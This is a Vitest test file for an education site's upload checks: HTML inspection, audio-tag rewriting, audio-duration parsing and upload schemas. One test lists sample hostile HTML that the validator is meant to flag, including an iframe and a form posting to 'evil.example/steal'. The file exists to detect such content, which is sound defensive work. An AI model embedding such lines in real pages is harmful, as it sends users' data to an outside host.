import { describe, expect, it } from "vitest";

import { adtsDuration, audioDurationSec, matchesAudioMagic, mp3Duration, mvhdDuration, oggDuration } from "@/lib/elaborations/audio";
import { AUDIO_PLACEHOLDER, decodeUtf8, describeHtmlProblems, inspectElaborationHtml, looksLikeHtml, withAudioPlaceholder } from "@/lib/elaborations/html";
import { elabAudioKey, elabHtmlKey, isTmpUploadKey } from "@/lib/r2/keys";
import { createElaborationSchema } from "@/lib/validation/elaboration.schema";
import { uploadUrlSchema } from "@/lib/validation/upload.schema";

// docs/15 P1.3: elaboration finalize checks (pure parts).

const ID = "0123456789abcdef01234567";
const SHA = "ab".repeat(32);

describe("elaboration HTML checks", () => {
  const ok = `<!DOCTYPE html>
<html><head>
<link href="https://fonts.googleapis.com/css2?family=Kalam" rel="stylesheet">
<script>const x = 1; fetch("data.json");</script>
</head><body><audio id="audio" preload="auto" src="2021_AL_Physics.m4a"></audio></body></html>`;

  it("accepts a self-contained page with Google Fonts and relative fetches", () => {
    expect(inspectElaborationHtml(ok)).toEqual([]);
    expect(looksLikeHtml(ok)).toBe(true);
    expect(looksLikeHtml("<!-- c -->\n<html>")).toBe(true);
    expect(looksLikeHtml("%PDF-1.7")).toBe(false);
  });

  it("lists every offending line: external script, iframe, foreign form, absolute fetch / XHR", () => {
    const bad = [
      "<html>",
      '<script src="https://cdn.example/x.js"></script>',
      '<iframe src="https://evil.example"></iframe>',
      '<form action="https://evil.example/steal">',
      "fetch('https://api.example/track')",
      'xhr.open("POST", "//api.example/x")',
      '<form action="#">',
    ].join("\n");
    const problems = inspectElaborationHtml(bad);
    expect(problems.map((p) => p.line)).toEqual([2, 3, 4, 5, 6]);
    expect(describeHtmlProblems(problems)).toMatch(/line 2: External <script src>/);
    expect(describeHtmlProblems(problems, 2)).toMatch(/and 3 more/);
  });

  it("replaces <audio src> and <source src> inside audio with {{AUDIO_URL}}", () => {
    const out = withAudioPlaceholder(ok);
    expect(out.replaced).toBe(1);
    expect(out.html).toContain(`src="${AUDIO_PLACEHOLDER}"`);
    expect(out.html).not.toContain("2021_AL_Physics.m4a");
    const nested = withAudioPlaceholder("<audio controls><source src='a.mp3' type='audio/mpeg'><source src=b.ogg></audio><img src=x.png>");
    expect(nested.replaced).toBe(2);
    expect(nested.html).toContain("<img src=x.png>");
    expect(withAudioPlaceholder("<p>no audio</p>").replaced).toBe(0);
    // docs/16 F1: crossorigin on the audio would demand CORS from R2 → removed at finalize.
    const co = withAudioPlaceholder('<audio id="a" crossorigin="anonymous" src="x.m4a"></audio><link href="f" crossorigin>');
    expect(co.html).toBe(`<audio id="a" src="${AUDIO_PLACEHOLDER}"></audio><link href="f" crossorigin>`);
  });

  it("decodes strict UTF-8 only (Tamil text ok, Latin-1 bytes rejected)", () => {
    expect(decodeUtf8(new TextEncoder().encode("<p>பௌதிகவியல்</p>"))).toBe("<p>பௌதிகவியல்</p>");
    expect(decodeUtf8(new Uint8Array([0x3c, 0x70, 0xe9, 0x3e]))).toBeNull();
  });
});

// ── Audio ─────────────────────────────────────────────────────────────────────────────────────

const be32 = (n: number) => [(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff];
const str = (s: string) => [...s].map((c) => c.charCodeAt(0));
const atom = (type: string, body: number[]) => [...be32(8 + body.length), ...str(type), ...body];

describe("audio duration (no ffmpeg)", () => {
  it("reads MP4/M4A mvhd after walking top-level atoms (moov at the end)", async () => {
    // mvhd v0: ver/flags, ctime, mtime, timescale 1000, duration 1_095_000 ms (18:15)
    const mvhd = atom("mvhd", [0, 0, 0, 0, ...be32(0), ...be32(0), ...be32(1000), ...be32(1_095_000), ...new Array(80).fill(0)]);
    const file = new Uint8Array([...atom("ftyp", [...str("M4A "), 0, 0, 0, 0]), ...atom("mdat", new Array(500).fill(7)), ...atom("moov", mvhd)]);
    const read = async (s: number, e: number) => file.slice(s, e);
    expect(matchesAudioMagic(file, "m4a")).toBe(true);
    expect(await audioDurationSec("m4a", file.length, read)).toBe(1095);
    expect(mvhdDuration(new Uint8Array(mvhd))).toBe(1095);
  });

  it("MP3: Xing frame count, else CBR estimate; skips ID3", () => {
    // MPEG1 Layer III, 128 kbps, 44.1 kHz, stereo: FF FB 90 00
    const header = [0xff, 0xfb, 0x90, 0x00];
    const xing = [...header, ...new Array(32).fill(0), ...str("Xing"), 0, 0, 0, 1, ...be32(1000)];
    expect(mp3Duration(new Uint8Array(xing), 0, 1_000_000, false)).toBe(Math.round((1000 * 1152) / 44100));
    // CBR: 1.6 MB of 128 kbps = 100 s
    expect(mp3Duration(new Uint8Array([...header, ...new Array(200).fill(0)]), 0, 1_600_000, false)).toBe(100);
    expect(matchesAudioMagic(new Uint8Array(str("ID3")), "mp3")).toBe(true);
    expect(matchesAudioMagic(new Uint8Array(str("OggS")), "mp3")).toBe(false);
  });

  it("AAC ADTS: average frame length × 1024 samples", () => {
    const frame = (len: number) => {
      const f = new Array(len).fill(0);
      f[0] = 0xff;
      f[1] = 0xf1;
      f[2] = 0x50; // profile LC, sample rate index 4 (44.1 kHz)
      f[3] = (len >> 11) & 0x03;
      f[4] = (len >> 3) & 0xff;
      f[5] = (len & 0x07) << 5;
      return f;
    };
    const head = new Uint8Array(Array.from({ length: 10 }, () => frame(400)).flat());
    const size = 400 * 43_066; // ≈ 1000 s
    expect(adtsDuration(head, 0, size)).toBe(Math.round((43_066 * 1024) / 44100));
  });

  it("OGG Vorbis: last granule / sample rate", () => {
    const page = (granule: number) => [...str("OggS"), 0, 0, granule & 0xff, (granule >> 8) & 0xff, (granule >> 16) & 0xff, (granule >>> 24) & 0xff, 0, 0, 0, 0];
    const head = new Uint8Array([...str("OggS"), ...new Array(22).fill(0), 1, 30, 1, ...str("vorbis"), 0, 0, 0, 0, 2, 0x44, 0xac, 0, 0, ...new Array(40).fill(0)]);
    const tail = new Uint8Array([...new Array(100).fill(0), ...page(44100 * 60), ...new Array(30).fill(0)]);
    expect(oggDuration(head, tail)).toBe(60);
  });
});

describe("keys and schemas", () => {
  it("stores HTML / audio under elab/{id}/{sha8}/", () => {
    expect(elabHtmlKey(ID, SHA, "index")).toBe(`elab/${ID}/abababab/index.html`);
    expect(elabHtmlKey(ID, SHA, "mobile")).toBe(`elab/${ID}/abababab/mobile.html`);
    expect(elabAudioKey(ID, SHA, "m4a")).toBe(`elab/${ID}/abababab/audio.m4a`);
    expect(() => elabAudioKey(ID, SHA, "exe" as "m4a")).toThrow();
    expect(isTmpUploadKey("uploads/tmp/0123abcd-0123-4567-89ab-0123456789ab.m4a")).toBe(true);
    expect(isTmpUploadKey("uploads/tmp/0123abcd-0123-4567-89ab-0123456789ab.exe")).toBe(false);
  });

  it("limits HTML uploads to 2 MB, audio to 200 MB", () => {
    const base = { fileName: "x", sha256: SHA };
    expect(uploadUrlSchema.safeParse({ ...base, mime: "text/html", size: 2 * 1024 * 1024 }).success).toBe(true);
    expect(uploadUrlSchema.safeParse({ ...base, mime: "text/html", size: 2 * 1024 * 1024 + 1 }).success).toBe(false);
    expect(uploadUrlSchema.safeParse({ ...base, mime: "audio/mp4", size: 150 * 1024 * 1024 }).success).toBe(true);
    expect(uploadUrlSchema.safeParse({ ...base, mime: "audio/mp4", size: 201 * 1024 * 1024 }).success).toBe(false);
  });

  it("a video needs its audio; notes take one HTML file", () => {
    const html = { tmpKey: "uploads/tmp/0123abcd-0123-4567-89ab-0123456789ab.html", size: 10, sha256: SHA };
    const audio = { tmpKey: "uploads/tmp/0123abcd-0123-4567-89ab-0123456789ab.m4a", size: 10, sha256: SHA };
    const base = { medium: "ta", level: "al", subjectId: ID, year: 2021, isPaid: true, priceCents: 50_000, status: "draft", html };
    expect(createElaborationSchema.safeParse({ ...base, format: "html-video" }).success).toBe(false);
    expect(createElaborationSchema.safeParse({ ...base, format: "html-video", audio }).success).toBe(true);
    expect(createElaborationSchema.safeParse({ ...base, format: "html-notes" }).success).toBe(true);
    expect(createElaborationSchema.safeParse({ ...base, format: "html-notes", audio }).success).toBe(false);
    expect(createElaborationSchema.safeParse({ ...base, format: "html-notes", html: { ...html, tmpKey: audio.tmpKey } }).success).toBe(false);
  });
});
